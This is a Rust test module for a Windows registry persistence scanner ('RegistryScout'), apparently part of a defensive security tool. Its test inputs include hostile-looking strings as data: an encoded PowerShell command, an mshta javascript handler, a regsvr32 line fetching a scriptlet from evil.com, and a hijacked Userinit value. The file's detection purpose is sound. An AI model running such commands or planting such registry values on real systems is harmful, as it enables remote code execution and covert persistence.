#[cfg(test)]
mod tests {
    use crate::core::ModuleStatus;
    use crate::persistence::registry_scout::RegistryScout;

    #[test]
    fn test_registry_heuristics() {
        // Obfuscation
        assert_eq!(
            RegistryScout::is_suspicious(
                "powershell.exe -enc ZQBjAGgAbwAgACIASABhAGMAawBlAGQAIgA="
            ),
            Some("Encoded PowerShell")
        );
        assert_eq!(
            RegistryScout::is_suspicious("mshta.exe javascript:alert(1)"),
            Some("MSHTA Protocol Handler Execution")
        );
        assert_eq!(
            RegistryScout::is_suspicious("regsvr32.exe /s /u /i:http://evil.com/s.sct scrobj.dll"),
            Some("Squiblydoo / Regsvr32 Bypass")
        );

        // Untrusted Path
        assert_eq!(
            RegistryScout::is_suspicious("C:\\Users\\Public\\evil.exe"),
            Some("Untrusted Path")
        );
        assert_eq!(
            RegistryScout::is_suspicious("C:\\Windows\\Temp\\payload.exe"),
            Some("Untrusted Path")
        );

        // Script Engines
        assert_eq!(
            RegistryScout::is_suspicious("wscript.exe malware.vbs"),
            Some("Script Engine Host")
        );

        // Legitimate
        assert!(RegistryScout::is_suspicious("C:\\Program Files\\Browser\\browser.exe").is_none());
    }

    #[test]
    fn test_known_good_registry() {
        assert!(RegistryScout::is_known_good(
            "BootExecute",
            "autocheck autochk *"
        ));
        assert!(RegistryScout::is_known_good(
            "BootExecute",
            "autocheck autochk /q /v *"
        ));
        assert!(!RegistryScout::is_known_good(
            "BootExecute",
            "autocheck autochk * evil.exe"
        ));
        assert!(RegistryScout::is_known_good("Shell", "explorer.exe "));
        assert!(RegistryScout::is_known_good(
            "Userinit",
            "C:\\Windows\\system32\\userinit.exe,"
        ));
        assert!(!RegistryScout::is_known_good(
            "Userinit",
            r"C:\Windows\system32\userinit.exe,C:\ProgramData\update.exe"
        ));
        assert!(RegistryScout::is_known_good("AppInit_DLLs", ""));

        assert!(!RegistryScout::is_known_good(
            "Run",
            "C:\\Users\\Public\\malware.exe"
        ));
    }

    #[test]
    fn userinit_and_appinit_are_findings_without_a_bad_path_needle() {
        assert_eq!(
            RegistryScout::review_value(
                "Userinit",
                r"C:\Windows\System32\userinit.exe,C:\ProgramData\update.exe"
            ),
            Some("Userinit command")
        );
        assert_eq!(
            RegistryScout::review_value("AppInit_DLLs", r"C:\Windows\System32\evil.dll"),
            Some("AppInit_DLLs")
        );
        assert!(RegistryScout::review_value("AppInit_DLLs", "").is_none());
        assert!(
            RegistryScout::review_value("Userinit", r"C:\Windows\System32\userinit.exe,").is_none()
        );
    }

    #[test]
    fn percent_temp_expands_before_the_path_check() {
        let expanded = crate::core::whitelist::expand_with(r"%TEMP%\payload.exe", |name| {
            (name == "TEMP").then(|| r"C:\Users\Public\Temp".to_string())
        });
        assert_eq!(
            RegistryScout::is_suspicious(&expanded),
            Some("Untrusted Path")
        );
    }

    #[test]
    fn a_missing_hive_is_an_error_and_not_a_clean_scan() {
        let dir = tempfile::tempdir().expect("tempdir");
        let missing = dir.path().join("SYSTEM");
        let path = missing.to_string_lossy().to_string();
        let (message, score, status) = RegistryScout::scan_with(Some(&path), &[]);
        assert_eq!(score, 0);
        assert_eq!(status, ModuleStatus::Error);
        assert!(message.starts_with("Registry Analysis Failed"));
        assert!(!message.to_lowercase().contains("clean"));
    }

    #[test]
    fn offline_hive_with_persistence_scores_and_clean_hive_passes() {
        let dir = tempfile::tempdir().expect("tempdir");

        // 1. Synthetic hive with backdoor in ROOT\Run
        let hive_path = dir.path().join("SOFTWARE");
        let hive_data = crate::core::offline_hive::tests::create_synthetic_hive();
        std::fs::write(&hive_path, &hive_data).expect("write hive");

        let path_str = hive_path.to_string_lossy().to_string();
        let (message, score, status) = RegistryScout::scan_with(Some(&path_str), &[]);
        assert_eq!(status, ModuleStatus::Ok);
        assert!(score > 0);
        assert!(message.contains("CRITICAL: Offline Registry Persistence"));
        assert!(message.contains("beacon.exe"));

        // 2. Clean synthetic hive without persistence keys
        let clean_path = dir.path().join("CLEAN_HIVE");
        let mut clean_data = vec![0u8; 8192];
        clean_data[0..4].copy_from_slice(b"regf");
        clean_data[0x24..0x28].copy_from_slice(&0x20u32.to_le_bytes());
        clean_data[0x28..0x2C].copy_from_slice(&4096u32.to_le_bytes());
        let hbin = 0x1000;
        clean_data[hbin..hbin + 4].copy_from_slice(b"hbin");
        clean_data[hbin + 8..hbin + 12].copy_from_slice(&4096u32.to_le_bytes());
        // Cell nk
        clean_data[hbin + 0x20..hbin + 0x24].copy_from_slice(&(-64i32).to_le_bytes());
        let p = hbin + 0x24;
        clean_data[p..p + 2].copy_from_slice(b"nk");
        clean_data[p + 2..p + 4].copy_from_slice(&0x0024u16.to_le_bytes());
        clean_data[p + 0x48..p + 0x4A].copy_from_slice(&4u16.to_le_bytes());
        clean_data[p + 0x4C..p + 0x50].copy_from_slice(b"ROOT");
        std::fs::write(&clean_path, &clean_data).expect("write clean hive");

        let clean_str = clean_path.to_string_lossy().to_string();
        let (msg_clean, score_clean, status_clean) =
            RegistryScout::scan_with(Some(&clean_str), &[]);
        assert_eq!(status_clean, ModuleStatus::Ok);
        assert_eq!(score_clean, 0);
        assert!(msg_clean.contains("Verified offline registry hive. No anomalies detected."));
    }
}
